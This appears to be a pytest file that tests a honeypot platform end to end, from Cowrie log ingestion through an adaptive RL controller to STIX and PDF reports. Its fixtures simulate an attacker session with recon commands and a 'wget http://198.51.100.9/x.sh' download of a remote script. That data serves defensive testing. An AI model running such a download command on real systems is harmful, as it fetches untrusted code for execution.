"""The live vertical slice, end to end, without torch or Docker (audit F-01/F-03; adapted to Phase 15 v2, D-275).

Cowrie JSONL -> LogFollower -> LivePipeline v2 (classification at the D-072 cadence for labels -> the adaptive agent's
tracker: opening decision, state, P(s) from the controller's health) -> bounded worker queue -> controller service v2
over HTTP (202, then the final result) -> RLController -> CowrieHttpAdapter -> a fake Cowrie extension over HTTP. Then
the session closes: classify at close, finalize, STIX 2.1 + PDF report (Phase 17, D-365 to D-368), and the AI Core
read API serves the lifecycle.

Phase 15 v2 adaptations (each listed in PHASE15_V2_REPORT.md): the RB-2 policy and the D-174 gate are gone, so the
first decision comes at the opening batch without any classification; the controller is the v2 one; act needs a
pinned table (act-frozen); results arrive asynchronously, so the tests wait on the follower's idle tick.
"""
import json
import urllib.request

import pytest

from ai_core.api.server import ApiContext, make_server
from ai_core.config import Settings
from ai_core.orchestrator.controller_client import ControllerClient
from ai_core.persistence import connect, init_schema
from ai_core.reports import pdf, stix
from ai_core.service import ServiceSettings, build
from controller.session_status import HttpSessionStatus
from tests.classifier_fakes import MISSING, make_router
from tests.conftest import line, make_event
from tests.controller_fakes import FAKE_TOKEN, FakeExtensionServer
from tests.phase15v2_helpers import preferring_agent, serve, settle, v2_controller, write_table

SID = "a1b2c3d4e5f6"
RECON = ["uname -a", "cat /proc/cpuinfo", "free -m", "whoami", "id", "ls -la", "pwd", "w", "uptime", "ps aux",
         "df -h", "hostname", "cat /etc/issue", "lscpu", "ifconfig"]


def get(url):
    with urllib.request.urlopen(url, timeout=5) as r:
        return r.status, r.read()


@pytest.fixture
def lab(tmp_path):
    ext = FakeExtensionServer().start()
    ext.live.add(SID)
    db = tmp_path / "db" / "platform.sqlite3"
    db.parent.mkdir()
    conn = connect(db)
    init_schema(conn)
    api_ctx = ApiContext(db, report_dir=tmp_path / "reports")
    api = make_server(api_ctx, "127.0.0.1", 0)
    api_url = serve(api)
    ctrl, svc, csrv, ctrl_url = v2_controller(ext.base_url, FAKE_TOKEN, HttpSessionStatus(api_url),
                                              tmp_path / "controller.sqlite3")
    pipelines = []
    yield {"ext": ext, "conn": conn, "db": db, "api_url": api_url, "ctrl_url": ctrl_url, "tmp": tmp_path,
           "api_ctx": api_ctx, "ctrl": ctrl, "pipelines": pipelines}
    for p in pipelines:
        p.close()
    csrv.shutdown(); api.shutdown(); svc.stop(); ext.stop(); conn.close()


def wire(lab, mode="act-frozen", prefer=1):
    """The service's own wiring; act-frozen pins a table that prefers ``prefer`` (1 = Return to safe profile)."""
    table = lab["tmp"] / "state" / "adaptive" / "qtable.json"
    env = {"ORCHESTRATOR_MODE": mode, "CONTROLLER_URL": lab["ctrl_url"], "REPORT_DIR": str(lab["tmp"] / "reports"),
           "STATE_DIR": str(lab["tmp"] / "state")}
    if mode == "act-frozen":
        env["ADAPTIVE_QTABLE_SHA256"] = write_table(table, preferring_agent(prefer))
    settings = Settings.from_env({"COWRIE_LOG_DIR": str(lab["tmp"]), "DATABASE_DIR": str(lab["db"].parent)})
    router_factory = lambda: make_router(check_exc=MISSING)[0]          # noqa: E731 - rule fallback, real rules
    follower, pipeline, reports, api_ctx = build(settings, ServiceSettings.from_env(env), lab["conn"],
                                                 router_factory=router_factory)
    lab["pipelines"].append(pipeline)
    lab["api_ctx"].status_provider = api_ctx.status_provider
    assert pipeline.mode == mode
    return follower, pipeline


def write(path, events):
    with open(path, "ab") as f:
        for e in events:
            f.write(line(e))


def login(ts="2026-11-19T09:59:59.500000Z"):
    return make_event(session=SID, eventid="cowrie.login.success", ts=ts, username="root")


def session_events(cmds, start=0):
    return [make_event(session=SID, ts=f"2026-11-19T10:00:{start + i:02d}.000000Z", input=c) for i, c in enumerate(cmds)]


def test_live_slice_decides_applies_reports_and_serves(lab):
    log = lab["tmp"] / "cowrie.json"
    write(log, [make_event(session=SID, eventid="cowrie.session.connect", ts="2026-11-19T09:59:59.000000Z")])
    follower, pipeline = wire(lab)
    write(log, [login()] + session_events(RECON[:3]))
    follower.replay()
    conn = lab["conn"]
    settle(pipeline, conn, "action_results", 1)
    assert conn.execute("SELECT COUNT(*) FROM predictions").fetchone()[0] == 0        # before the D-072 checkpoint
    d = dict(conn.execute("SELECT * FROM adaptive_decisions").fetchone())             # D-222: no classification needed
    assert (d["kind"], d["mode"], d["policy"], d["selected_action"], d["submitted"]) == (
        "opening", "act-frozen", "agent", 1, 1)
    assert d["qtable_sha256"] == pipeline.loaded_sha256 and d["config_sha256"] == pipeline.config_sha256
    assert 1 in json.loads(d["permitted_json"]) and 2 not in json.loads(d["permitted_json"])   # A is active: = No-op
    r = dict(conn.execute("SELECT * FROM action_results").fetchone())
    assert (r["status"], r["result_code"]) == ("applied", "profile_applied")
    assert lab["ext"].entries[SID] == "SAFE_BASELINE"                                # the extension really changed
    assert conn.execute("SELECT applied_at FROM adaptive_decisions").fetchone()[0]
    # the controller kept its result durably and answers GET with the final record
    status, body = get(f"{lab['ctrl_url']}/api/v1/actions/{d['decision_id']}")
    assert status == 200 and json.loads(body)["status"] == "applied"

    write(log, session_events(RECON[3:] + ["wget http://198.51.100.9/x.sh"], start=3))
    follower.replay()
    pred = dict(conn.execute("SELECT * FROM predictions").fetchone())
    assert (pred["trigger"], pred["method"], pred["status"]) == ("first_checkpoint", "rule_fallback", "degraded")
    kinds = [k for (k,) in conn.execute("SELECT kind FROM adaptive_decisions ORDER BY rowid")]
    assert kinds == ["opening", "command"]                                           # one decision per batch
    second = dict(conn.execute("SELECT * FROM adaptive_decisions ORDER BY rowid DESC").fetchone())
    assert json.loads(second["features_json"])["profile_family"] == "SAFE"            # the confirmed profile

    # the session closes: classify at close, finalize, report (Phase 17: lifecycle, observed-data-only STIX, embedded-font PDF)
    write(log, [make_event(session=SID, eventid="cowrie.session.closed", ts="2026-11-19T10:01:00.000000Z",
                           duration_ms=61000)])
    follower.replay()
    assert conn.execute("SELECT trigger FROM predictions ORDER BY rowid DESC").fetchone()[0] == "close"
    assert conn.execute("SELECT COUNT(*) FROM session_finalization").fetchone()[0] == 1
    rep = dict(conn.execute("SELECT * FROM reports").fetchone())
    assert rep["status"] == "ready" and rep["error"] is None and rep["generated_at"]          # Phase 17 lifecycle
    bundle = json.loads((lab["tmp"] / "reports" / rep["stix_path"]).read_text())
    assert stix.validate_bundle(bundle) == [] and not [o for o in bundle["objects"] if o["type"] == "indicator"]   # D-368
    text = pdf.extract_text((lab["tmp"] / "reports" / rep["pdf_path"]).read_bytes())
    assert "10.77.10.20" in text and "10.77.10.20" in json.dumps(bundle)                # T14: same facts in both

    # the read API shows the lifecycle
    _, body = get(f"{lab['api_url']}/api/v1/sessions/{SID}")
    detail = json.loads(body)
    assert detail["status"] == "closed" and detail["report"]["report_id"] == rep["report_id"]
    assert [(x["status"], x["executed_action"]) for x in detail["decisions"]] == [("applied", 1), ("not_submitted", 0)]
    _, body = get(f"{lab['api_url']}/api/v1/sessions?status=closed")
    assert [i["session_id"] for i in json.loads(body)["items"]] == [SID]

    # replaying everything again changes nothing (idempotent reports, no new decisions)
    n = conn.execute("SELECT COUNT(*) FROM adaptive_decisions").fetchone()[0]
    follower.replay()
    assert conn.execute("SELECT COUNT(*) FROM adaptive_decisions").fetchone()[0] == n
    assert conn.execute("SELECT COUNT(*) FROM reports").fetchone()[0] == 1


def test_shadow_mode_decides_but_never_submits(lab):
    log = lab["tmp"] / "cowrie.json"
    follower, pipeline = wire(lab, mode="shadow")
    before = pipeline.loaded_sha256
    write(log, [login()] + session_events(RECON + ["wget http://198.51.100.9/x.sh"]))
    follower.replay()
    d = dict(lab["conn"].execute("SELECT * FROM adaptive_decisions").fetchone())
    assert (d["mode"], d["submitted"], d["kind"]) == ("shadow", 0, "opening")
    assert lab["conn"].execute("SELECT COUNT(*) FROM action_results").fetchone()[0] == 0
    assert lab["conn"].execute("SELECT COUNT(*) FROM adaptive_transitions").fetchone()[0] == 0
    assert SID not in lab["ext"].entries and pipeline.agent.updates == 0 and before is not None


def test_unverified_profiles_are_never_submitted(lab):
    log = lab["tmp"] / "cowrie.json"
    lab["ext"].hook_ok = False                       # the extension reports its hook disabled: nothing is verified
    lab["ctrl"].adapter.health(force=True)           # skip the adapter's 5 s health cache
    follower, pipeline = wire(lab)
    write(log, [login()] + session_events(RECON + ["wget http://198.51.100.9/x.sh"]))
    follower.replay()
    d = dict(lab["conn"].execute("SELECT * FROM adaptive_decisions").fetchone())
    assert (json.loads(d["permitted_json"]), d["selected_action"], d["submitted"]) == ([0], 0, 0)
    assert lab["conn"].execute("SELECT COUNT(*) FROM action_results").fetchone()[0] == 0


def test_controller_down_is_recorded_and_ingestion_continues(lab):
    log = lab["tmp"] / "cowrie.json"
    follower, pipeline = wire(lab)
    pipeline.worker.controller = ControllerClient("http://127.0.0.1:9", timeout_s=0.5)   # the published mask stays
    write(log, [login()] + session_events(RECON + ["wget http://198.51.100.9/x.sh"]))
    follower.replay()
    settle(pipeline, lab["conn"], "action_results", 1)
    r = dict(lab["conn"].execute("SELECT * FROM action_results").fetchone())
    assert (r["status"], r["result_code"]) == ("failed", "controller_unreachable")
    assert lab["conn"].execute("SELECT command_count FROM sessions").fetchone()[0] == 16
